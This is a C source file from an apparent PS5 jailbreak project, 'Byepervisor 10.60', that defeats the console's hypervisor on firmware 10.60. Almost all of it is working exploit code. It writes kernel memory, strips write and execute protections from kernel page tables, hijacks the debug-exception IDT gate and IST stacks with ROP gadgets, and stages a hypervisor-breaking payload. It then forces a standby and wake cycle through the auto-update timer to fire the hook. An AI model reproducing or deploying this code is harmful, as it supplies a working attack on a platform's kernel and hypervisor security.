// 10.60 GameOS-return carrier. Layout and 16-CPU IST fallbacks follow
// ps5-linux-loader/source/hv_defeat_1160.c (GPL-3.0); no Linux takeover hooks.
#include <stdio.h>
#include <string.h>
#include <stdint.h>
#include <pthread.h>
#include <unistd.h>
#include <dlfcn.h>
#include <ps5/kernel.h>
#include "kdlsym.h"
#include "khook.h"
#include "paging.h"
#include "util.h"
extern unsigned char break_hv[];
extern unsigned int break_hv_len;
extern int send_1060_result(const char *result);
typedef void *SceKernelEventFlag;
int sceKernelClearEventFlag(SceKernelEventFlag event, uint64_t mask);
int sceKernelSetEventFlag(SceKernelEventFlag event, uint64_t bits);
int sceSystemStateMgrEnterStandby(void);
int sceSystemStateMgrStartVshAutoUpdateTimer(void);
int sceSystemStateMgrVshAutoUpdate(void);
int sceSystemStateMgrWaitVshAutoUpdateVerifyDone(void);
int sceSystemStateMgrWakeUp(unsigned int trigger);
int sceRegMgrGetBin(long key, void *value, int size);
int sceRegMgrSetBin(long key, const void *value, int size);

#define SYSTEM_UPDATE_NEXT_CHECK 0x02800700L
#define SCE_RTC_TICKS_PER_SECOND 1000000ULL
#define AUTO_WAKE_DELAY_SECONDS 60ULL
#define SYSTEM_WAKE_TRIGGER_MISC 1U
#define SYSTEM_SERVICE_STATE_EVENT_OFFSET 0x44288ULL
#define SYSTEM_SERVICE_REQUEST_EVENT_OFFSET 0x44290ULL
#define SYSTEM_STATE_REASON_CLEAR_MASK 0xffff0000ffffffffULL
#define SYSTEM_WAKE_REQUEST_EVENT 0x800ULL

#define NCPU 16
#define AP_PA 0x3ffff000ULL
#define CAVE_ORACLE 0x440ULL
#define CAVE_FALLBACK 0x1400ULL
#define CAVE_SOURCE 0x2800ULL
#define CAVE_SAVE 0x3000ULL
#define CAVE_STASH 0x3400ULL
#define CAVE_STATE 0x3000ULL
#define STATE_ARMED 0x493950524f444152ULL
#define AP_MODE 0x313631312d504142ULL
#define MARK_ENTERED 0x454e544552454431ULL
#define MARK_STRIKE 0x31454b4952545356ULL
#define MARK_DONE 0x444f4e452d415031ULL
#define CHAIN_MARK 0x434841494e2d3031ULL
#define TSS_SLOT(base, cpu) ((base) + (uint64_t)(cpu) * 0x68 + 0x4c)

static char g_arm_report[256];

static void *send_arm_report_thread(void *unused)
{
  (void)unused;
  if (send_1060_result(g_arm_report) != 0)
    printf("10.60 arm result listener was not collected before suspend\n");
  return NULL;
}

static void send_arm_report_async(const char *report)
{
  pthread_t thread;

  snprintf(g_arm_report, sizeof(g_arm_report), "%s", report);
  if (pthread_create(&thread, NULL, send_arm_report_thread, NULL) == 0)
    pthread_detach(thread);
  else
    printf("10.60 could not start async arm-report thread\n");
}

static int restore_vsh_auto_update_next_check(uint64_t saved)
{
  uint64_t verify = ~saved;
  int rc = sceRegMgrSetBin(SYSTEM_UPDATE_NEXT_CHECK, &saved, sizeof(saved));

  if (rc == 0)
    rc = sceRegMgrGetBin(SYSTEM_UPDATE_NEXT_CHECK, &verify, sizeof(verify));
  if (rc == 0 && verify != saved)
    rc = -1;

  printf("10.60 auto-wake: restore next_check=%016lx rc=0x%x\n", saved, rc);
  return rc;
}

static int arm_vsh_auto_update_wake(uint64_t delay_seconds,
                                    uint64_t *scheduled_tick,
                                    uint64_t *saved_tick,
                                    int *timer_result,
                                    int *wait_result,
                                    int *update_result)
{
  typedef int (*rtc_get_current_tick_fn)(uint64_t *);
  void *rtc;
  rtc_get_current_tick_fn get_tick;
  uint64_t saved = 0, now = 0, wake, verify = 0;
  int rc, timer_rc, wait_rc, update_rc;

  *timer_result = -1;
  *wait_result = -1;
  *update_result = -1;

  rc = sceRegMgrGetBin(SYSTEM_UPDATE_NEXT_CHECK, &saved, sizeof(saved));
  if (rc != 0) {
    printf("10.60 auto-wake: read next_check failed: 0x%x\n", rc);
    return rc;
  }

  rtc = dlopen("libSceRtc.sprx", RTLD_LAZY);
  if (!rtc) {
    printf("10.60 auto-wake: dlopen(libSceRtc.sprx) failed: %s\n", dlerror());
    return -1;
  }
  get_tick = (rtc_get_current_tick_fn)dlsym(rtc, "sceRtcGetCurrentTick");
  if (!get_tick) {
    printf("10.60 auto-wake: dlsym(sceRtcGetCurrentTick) failed: %s\n",
           dlerror());
    dlclose(rtc);
    return -1;
  }

  rc = get_tick(&now);
  dlclose(rtc);
  if (rc != 0) {
    printf("10.60 auto-wake: sceRtcGetCurrentTick failed: 0x%x\n", rc);
    return rc;
  }
  if (delay_seconds > UINT64_MAX / SCE_RTC_TICKS_PER_SECOND ||
      now > UINT64_MAX - delay_seconds * SCE_RTC_TICKS_PER_SECOND)
    return -1;
  wake = now + delay_seconds * SCE_RTC_TICKS_PER_SECOND;

  rc = sceRegMgrSetBin(SYSTEM_UPDATE_NEXT_CHECK, &wake, sizeof(wake));
  if (rc != 0)
    return rc;
  rc = sceRegMgrGetBin(SYSTEM_UPDATE_NEXT_CHECK, &verify, sizeof(verify));
  if (rc != 0 || verify != wake) {
    restore_vsh_auto_update_next_check(saved);
    return rc != 0 ? rc : -1;
  }

  timer_rc = sceSystemStateMgrStartVshAutoUpdateTimer();
  *timer_result = timer_rc;
  if (timer_rc != 0) {
    rc = timer_rc;
    goto fail;
  }
  wait_rc = sceSystemStateMgrWaitVshAutoUpdateVerifyDone();
  *wait_result = wait_rc;
  if (wait_rc != 0) {
    rc = wait_rc;
    goto fail;
  }
  update_rc = sceSystemStateMgrVshAutoUpdate();
  *update_result = update_rc;
  if (update_rc != 0) {
    rc = update_rc;
    goto fail;
  }

  *scheduled_tick = wake;
  *saved_tick = saved;
  printf("10.60 auto-wake: deadline=%016lx timer=0x%x wait=0x%x update=0x%x\n",
         wake, timer_rc, wait_rc, update_rc);
  return 0;

fail:
  restore_vsh_auto_update_next_check(saved);
  return rc;
}

static int queue_pre_suspend_wake(void)
{
  Dl_info info;
  uintptr_t base;
  SceKernelEventFlag state_event, request_event;
  int clear_rc, reason_rc, request_rc;

  memset(&info, 0, sizeof(info));
  if (!dladdr((const void *)sceSystemStateMgrWakeUp, &info) ||
      !info.dli_fbase) {
    printf("10.60 auto-wake: dladdr(SystemStateMgrWakeUp) failed\n");
    return -1;
  }

  base = (uintptr_t)info.dli_fbase;
  state_event = *(SceKernelEventFlag *)
      (base + SYSTEM_SERVICE_STATE_EVENT_OFFSET);
  request_event = *(SceKernelEventFlag *)
      (base + SYSTEM_SERVICE_REQUEST_EVENT_OFFSET);
  if (!state_event || !request_event) {
    printf("10.60 auto-wake: SystemService event flags are unavailable\n");
    return -1;
  }

  /*
   * The exported WakeUp() refuses to post unless its cached state is already
   * MAIN_ON_STANDBY. EnterStandby() has posted request 0x400 at this point.
   * Queue the same reason and request bits WakeUp(MISC) would post, without
   * changing the cached state, to test whether SysCore defers request 0x800
   * across the final suspend handoff.
   */
  clear_rc = sceKernelClearEventFlag(state_event,
                                     SYSTEM_STATE_REASON_CLEAR_MASK);
  reason_rc = clear_rc ? clear_rc :
      sceKernelSetEventFlag(state_event,
                            (uint64_t)SYSTEM_WAKE_TRIGGER_MISC << 32);
  request_rc = reason_rc ? reason_rc :
      sceKernelSetEventFlag(request_event, SYSTEM_WAKE_REQUEST_EVENT);
  printf("10.60 auto-wake: prequeue clear=0x%x reason=0x%x request=0x%x\n",
         clear_rc, reason_rc, request_rc);
  return request_rc;
}


static int readk(uint64_t va, void *out, size_t len)
{
  return kernel_copyout(va, out, len);
}
static int writek(uint64_t va, const void *in, size_t len)
{
  return kernel_copyin(in, va, len);
}
static int readq(uint64_t va, uint64_t *out)
{
  return readk(va, out, sizeof(*out));
}
static int writeq(uint64_t va, uint64_t value)
{
  return writek(va, &value, sizeof(value));
}
static int checked_write(uint64_t va, const void *data, size_t len)
{
  uint8_t verify[0x400];
  if (len > sizeof(verify) || writek(va, data, len) ||
      readk(va, verify, len))
    return -1;
  return memcmp(verify, data, len) ? -1 : 0;
}
static int checked_q(uint64_t va, uint64_t value)
{
  uint64_t actual;
  return writeq(va, value) || readq(va, &actual) || actual != value ? -1 : 0;
}

// Walk the live kernel CR3 directly: the SDK's 13.x recursive-map globals
// are not supplied by the 10.60 offset table.
static int make_ap_executable(uint64_t cr3, uint64_t dmap)
{
  uint64_t table = cr3;
  const uint64_t va = dmap + AP_PA;
  for (int level = 0; level < 4; ++level) {
    uint64_t entry, addr = dmap + (table & 0x000ffffffffff000ULL) +
                           (((va >> (39 - level * 9)) & 0x1ff) * 8);
    if (readq(addr, &entry) || !(entry & 1))
      return -1;
    if (entry & (1ULL << 63)) {
      entry &= ~(1ULL << 63);
      if (checked_q(addr, entry))
        return -1;
    }
    if ((level == 1 || level == 2) && (entry & 0x80))
      return 0;
    if (level == 3)
      return 0;
    table = entry;
  }
  return -1;
}

static int enable_kernel_text_writes(uint64_t cr3, uint64_t dmap)
{
  const uint64_t end = KERNEL_ADDRESS_DATA_BASE;
  uint64_t va = ktext(0);

  if (!va || end <= va)
    return -1;

  while (va < end) {
    uint64_t entry, table = cr3;

    // Resolve the PML4E and PDPTE, then retain the PDE address so one walk
    // covers every 4 KiB page in this 2 MiB region.
    for (int level = 0; level < 2; ++level) {
      uint64_t entry_addr =
          dmap + (table & 0x000ffffffffff000ULL) +
          (((va >> (39 - level * 9)) & 0x1ff) * 8);
      if (readq(entry_addr, &entry) || !(entry & 1) ||
          (level == 1 && (entry & 0x80)))
        return -1;
      table = entry;
    }

    uint64_t pde_addr =
        dmap + (table & 0x000ffffffffff000ULL) +
        (((va >> 21) & 0x1ff) * 8);
    uint64_t pde;
    if (readq(pde_addr, &pde) || !(pde & 1))
      return -1;

    uint64_t writable_pde = pde;
    CLEAR_PDE_BIT(writable_pde, XOTEXT);
    SET_PDE_BIT(writable_pde, RW);
    if (writable_pde != pde && checked_q(pde_addr, writable_pde))
      return -1;

    uint64_t region_end = (va + 0x200000) & ~0x1fffffULL;
    if (region_end > end)
      region_end = end;
    if (pde & 0x80) {
      va = region_end;
      continue;
    }

    uint64_t pt = pde & 0x000ffffffffff000ULL;
    while (va < region_end) {
      uint64_t pte_addr = dmap + pt + (((va >> 12) & 0x1ff) * 8);
      uint64_t pte;
      if (readq(pte_addr, &pte) || !(pte & 1))
        return -1;
      uint64_t writable_pte = pte;
      CLEAR_PDE_BIT(writable_pte, XOTEXT);
      SET_PDE_BIT(writable_pte, RW);
      if (writable_pte != pte && checked_q(pte_addr, writable_pte))
        return -1;
      va += 0x1000;
    }
  }
  return 0;
}


static int restore_ists(uint64_t tss, const uint64_t saved[NCPU])
{
  int failed = 0;
  for (int i = 0; i < NCPU; ++i)
    failed |= writeq(TSS_SLOT(tss, i), saved[i]) != 0;
  for (int i = 0; i < NCPU; ++i) {
    uint64_t actual;
    failed |= readq(TSS_SLOT(tss, i), &actual) != 0 || actual != saved[i];
  }
  return failed ? -1 : 0;
}

static int validate_tss(uint64_t tss, int db_ist, uint64_t saved[NCPU])
{
  uint64_t rsp[NCPU], db_stack[NCPU];
  for (int cpu = 0; cpu < NCPU; ++cpu) {
    uint64_t base = tss + (uint64_t)cpu * 0x68;
    if (readq(base + 4, &rsp[cpu]) ||
        readq(base + 0x24 + (db_ist - 1) * 8, &db_stack[cpu]) ||
        readq(TSS_SLOT(tss, cpu), &saved[cpu]) ||
        (rsp[cpu] >> 47) != 0x1ffff || !db_stack[cpu] || saved[cpu])
      return -1;
    for (int prior = 0; prior < cpu; ++prior)
      if (rsp[cpu] == rsp[prior] || db_stack[cpu] == db_stack[prior])
        return -1;
  }
  return 0;
}

static int stage_fallbacks(uint64_t cave)
{
  for (int cpu = 1; cpu < NCPU; ++cpu) {
    uint64_t va = cave + CAVE_FALLBACK + (uint64_t)(cpu - 1) * 0x100;
    uint8_t chain[0x100] = {0};
    uint64_t iret = kgadget(KERNEL_GADGET_IRETQ);
    uint64_t pop_rsp = kgadget(KERNEL_GADGET_POP_RSP);
    uint64_t trampoline = va + 0x20;
    memcpy(chain + 0x20, &iret, 8);
    memcpy(chain + 0x50, &pop_rsp, 8);
    memcpy(chain + 0x58, &trampoline, 8);
    if (checked_write(va, chain, sizeof(chain)))
      return -1;
  }
  return 0;
}

static int check_results(uint64_t cave, uint64_t tss,
                         const uint64_t saved[NCPU], uint64_t gate_lo,
                         uint64_t gate_hi)
{
  uint64_t result[8], detail[7], gate[2];
  if (readk(cave + CAVE_ORACLE, result, sizeof(result)))
    return -1;
  if (result[3] != MARK_DONE)
    return 0; // not yet resumed / AP still executing
  if (readk(cave + CAVE_STASH, detail, sizeof(detail)) ||
      readk(kdlsym(KERNEL_SYM_IDT_ARRAY) + 16, gate, sizeof(gate)))
    return -1;
  // A failed AP scan still requires IST cleanup. Never restore until the
  // original #DB gate is back, otherwise ordinary debug traps may fault.
  if (gate[0] != gate_lo || gate[1] != gate_hi)
    return -2;
  int cleanup_error = restore_ists(tss, saved);
  if (!cleanup_error)
    cleanup_error = checked_q(cave + CAVE_STATE, 0);
  if (cleanup_error)
    return -3;
  if (result[0] != MARK_ENTERED || result[1] != MARK_STRIKE ||
      result[5] || result[6] != NCPU || result[7] != NCPU ||
      detail[0] || detail[2] != 1 || detail[3] != NCPU ||
      detail[5] != NCPU || detail[6] != NCPU) {
    printf("10.60 AP failed: error=%lu self=%lu targets=%lu written=%lu verified=%lu\n",
           detail[0], detail[2], detail[3], detail[5], detail[6]);
    return -4;
  }
  printf("10.60 AP verified: 16/16 VMCBs; all IST6 slots restored\n");
  notifyf("Byepervisor 10.60: 16/16 VMCBs; all IST6 slots restored");
  return 1;
}

int hv1060_run(void)
{
  uint64_t proc, vmspace, pmap, pml4, cr3, dmap, gate[2], saved[NCPU];
  uint64_t cave = kdlsym(KERNEL_SYM_DATA_CAVE);
  uint64_t tss = kdlsym(KERNEL_SYM_COMMON_TSS);
  uint64_t idt = kdlsym(KERNEL_SYM_IDT_ARRAY);
  uint64_t oracle = cave + CAVE_ORACLE;
  uint64_t state;
  khook_t hook;
  kh_chain_t chain;
  uint8_t chain_buf[0x800], source[0x800] = {0};
  uint64_t armed_gate, armed_ist, expected_gate, pivot;
  uint64_t wake_tick = 0, saved_next_check = 0;
  char arm_report[256];
  int autowake_rc = -1, timer_rc = -1, wait_rc = -1, update_rc = -1;
  int prequeue_rc = -1, db_ist, r, rollback_error;

  if (kernel_get_fw_version() != 0x10600006 ||
      sceKernelGetMainSocId() != 0x840f80 ||
      !cave || !tss || !idt || break_hv_len == 0 ||
      break_hv_len > sizeof(source))
    return -1; // regular retail 10.60 only
  proc = kernel_get_proc(0);
  if (!proc || readq(proc + KERNEL_OFFSET_PROC_P_VMSPACE, &vmspace) ||
      !vmspace || readq(vmspace + 0x1d8, &pmap) || !pmap ||
      readq(pmap + 0x20, &pml4) || readq(pmap + 0x28, &cr3) ||
      !pml4 || !cr3 || (pml4 >> 48) != 0xffff || (cr3 & 0xfff) ||
      cr3 >= 0x1000000000ULL || ((pml4 - cr3) & 0x3fff))
    return -2;
  dmap = pml4 - cr3;
  kdset_dmap_1060(dmap);
  // Mirror the original 13.x carrier's prerequisite for CPU affinity.
  if (kernel_set_ucred_authid(getpid(), 0x4800000000000007ULL))
    return -3;
  if (pin_to_core(0) || get_cpu_core() != 15 ||
      readk(idt + 16, gate, sizeof(gate)) ||
      !(gate[0] & (1ULL << 47)))
    return -3;
  if (readq(cave + CAVE_STATE, &state))
    return -4;
  if (state == STATE_ARMED) {
    // On restart, the gate and IST6 slots may still be hooked. Recover the
    // original values from the verified persistent save block.
    if (readq(cave + CAVE_SAVE + 8, &gate[0]) ||
        readq(cave + CAVE_SAVE + 16, &gate[1]) ||
        readk(cave + CAVE_SAVE + 0x18, saved, sizeof(saved)))
      return -4;
    for (;;) {
      r = check_results(cave, tss, saved, gate[0], gate[1]);
      if (r) return r == 1 ? 0 : r;
      sceKernelSleep(1);
    }
  }
  if (state != 0)
    return -5;
  db_ist = (gate[0] >> 32) & 7;
  // The pivot changes only the gate's low qword. Reject a descriptor whose
  // high half would differ before mutating any kernel state.
  if (db_ist < 1 ||
      gate[1] != (kgadget(KERNEL_GADGET_PIVOT_ADD_RSP28_RET) >> 32) ||
      validate_tss(tss, db_ist, saved))
    return -4;
  if (make_ap_executable(cr3, dmap))
    return -6;
  if (enable_kernel_text_writes(cr3, dmap))
    return -17;
  printf("10.60 kernel text is readable and writable after resume\n");
  memcpy(source, break_hv, break_hv_len);
  if (checked_write(cave + CAVE_SOURCE, source, 0x400) ||
      checked_write(cave + CAVE_SOURCE + 0x400, source + 0x400, 0x400) ||
      stage_fallbacks(cave))
    return -7;
  if (checked_q(oracle, 0) || checked_q(oracle + 0x08, 0) ||
      checked_q(oracle + 0x18, 0) || checked_q(oracle + 0x20, 0))
    return -8;
  for (int i = 0; i < 7; ++i)
    if (checked_q(cave + CAVE_STASH + (uint64_t)i * 8, 0))
      return -8;
  if (kh_init(&hook, readk, writek, ktext(0), cave, 6))
    return -9;
  hook.tss_stride = 0x68;
  hook.oneshot = 1;
  kh_set_tables(&hook, idt, tss);
  kh_set_core(&hook, 0);
  kh_set_hook_target(&hook, kdlsym(KERNEL_SYM_HV_MP_STARTUP_CALL));
  kh_set_resume_rsi(&hook, dmap + AP_PA);
  kh_set_resume_rdx(&hook, cr3);
  kh_chain_init(&chain, chain_buf, sizeof(chain_buf));
  kh_chain_store(&chain, idt + 16, gate[0]);
  kh_chain_store(&chain, oracle + 0x20, CHAIN_MARK);
  kh_chain_memcpy(&chain, dmap + AP_PA, cave + CAVE_SOURCE, 0x800);
  kh_chain_store(&chain, dmap + AP_PA + 0xf00,
                 kdlsym(KERNEL_SYM_MP_STARTUP_INIT_VECTOR));
  kh_chain_store(&chain, dmap + AP_PA + 0xf08, dmap);
  kh_chain_store(&chain, dmap + AP_PA + 0xf10, oracle);
  kh_chain_store(&chain, dmap + AP_PA + 0xf18, 0); // regular retail HV offset
  kh_chain_store(&chain, dmap + AP_PA + 0xf20, cave + CAVE_STASH);
  kh_chain_store(&chain, dmap + AP_PA + 0xf28, dmap + AP_PA);
  kh_chain_store(&chain, dmap + AP_PA + 0xf30, cr3);
  kh_chain_store(&chain, dmap + AP_PA + 0xf38, AP_MODE);
  if (chain.err || checked_q(cave + CAVE_SAVE + 8, gate[0]) ||
      checked_q(cave + CAVE_SAVE + 16, gate[1]))
    return -10;
  for (int i = 0; i < NCPU; ++i)
    if (checked_q(cave + CAVE_SAVE + 0x18 + (uint64_t)i * 8, saved[i]))
      return -10;
  if (checked_q(cave + CAVE_STATE, STATE_ARMED))
    return -10;
  for (int cpu = 1; cpu < NCPU; ++cpu)
    if (checked_q(TSS_SLOT(tss, cpu),
                  cave + CAVE_FALLBACK + (uint64_t)(cpu - 1) * 0x100 + 0x50)) {
      r = -11;
      goto rollback;
    }
  r = kh_install(&hook, &chain);
  if (r) {
    r = -12;
    goto rollback;
  }
  kh_trigger(&hook);
  pivot = kgadget(KERNEL_GADGET_PIVOT_ADD_RSP28_RET);
  expected_gate = (pivot & 0xffff) | (gate[0] & 0xffff0000ULL) |
                  (6ULL << 32) | (0x8eULL << 40) |
                  (((pivot >> 16) & 0xffff) << 48);
  if (readq(idt + 16, &armed_gate) ||
      readq(TSS_SLOT(tss, 0), &armed_ist) ||
      readq(cave + CAVE_STATE, &state)) {
    notifyf("10.60 hook state unreadable; cold reboot required");
    return -14;
  }
  if (armed_gate != expected_gate || armed_ist != cave + 0x240 ||
      state != STATE_ARMED) {
    // With the original gate restored, #DB no longer uses IST6.
    if (armed_gate != gate[0] || restore_ists(tss, saved) ||
        checked_q(cave + CAVE_STATE, 0)) {
      notifyf("10.60 gate/IST mismatch; cold reboot required");
      return -15;
    }
    return -16;
  }
  autowake_rc = arm_vsh_auto_update_wake(AUTO_WAKE_DELAY_SECONDS,
                                          &wake_tick, &saved_next_check,
                                          &timer_rc, &wait_rc, &update_rc);
  snprintf(arm_report, sizeof(arm_report),
           "BYEPERVISOR_1060_ARMED gate=%016lx ist6=%016lx state=%016lx autowake=%d timer=%x wait=%x update=%x tick=%016lx\n",
           armed_gate, armed_ist, state, autowake_rc == 0, timer_rc, wait_rc,
           update_rc, wake_tick);
  printf("%s", arm_report);
  send_arm_report_async(arm_report);
  if (autowake_rc == 0)
    notifyf("Byepervisor 10.60 armed; automatic wake in %lus; rest in 3 seconds",
            (unsigned long)AUTO_WAKE_DELAY_SECONDS);
  else
    notifyf("10.60 automatic wake setup failed (0x%x); manual wake required",
            autowake_rc);

  sleep(3);
  r = sceSystemStateMgrEnterStandby();
  if (r != 0) {
    if (autowake_rc == 0)
      restore_vsh_auto_update_next_check(saved_next_check);
    notifyf("10.60 automatic rest request failed (0x%x); rolling back hook", r);
    goto rollback;
  }
  prequeue_rc = queue_pre_suspend_wake();
  notifyf("10.60 pre-suspend wake request queued: 0x%x", prequeue_rc);

  for (;;) {
    r = check_results(cave, tss, saved, gate[0], gate[1]);
    if (r) {
      if (autowake_rc == 0) {
        int restore_rc =
            restore_vsh_auto_update_next_check(saved_next_check);
        notifyf("10.60 auto-wake resume: prequeue=0x%x restore=0x%x",
                prequeue_rc, restore_rc);
      }
      return r == 1 ? 0 : r;
    }
    sceKernelSleep(1);
  }
rollback:
  // kh_install may have changed either half of the gate before reporting
  // failure. Restore the original gate *before* clearing fallback ISTs.
  rollback_error = checked_q(idt + 24, gate[1]);
  rollback_error |= checked_q(idt + 16, gate[0]);
  rollback_error |= restore_ists(tss, saved);
  rollback_error |= checked_q(cave + CAVE_STATE, 0);
  if (rollback_error) {
    notifyf("10.60 hook rollback failed; cold reboot required");
    return -13;
  }
  return r;
}
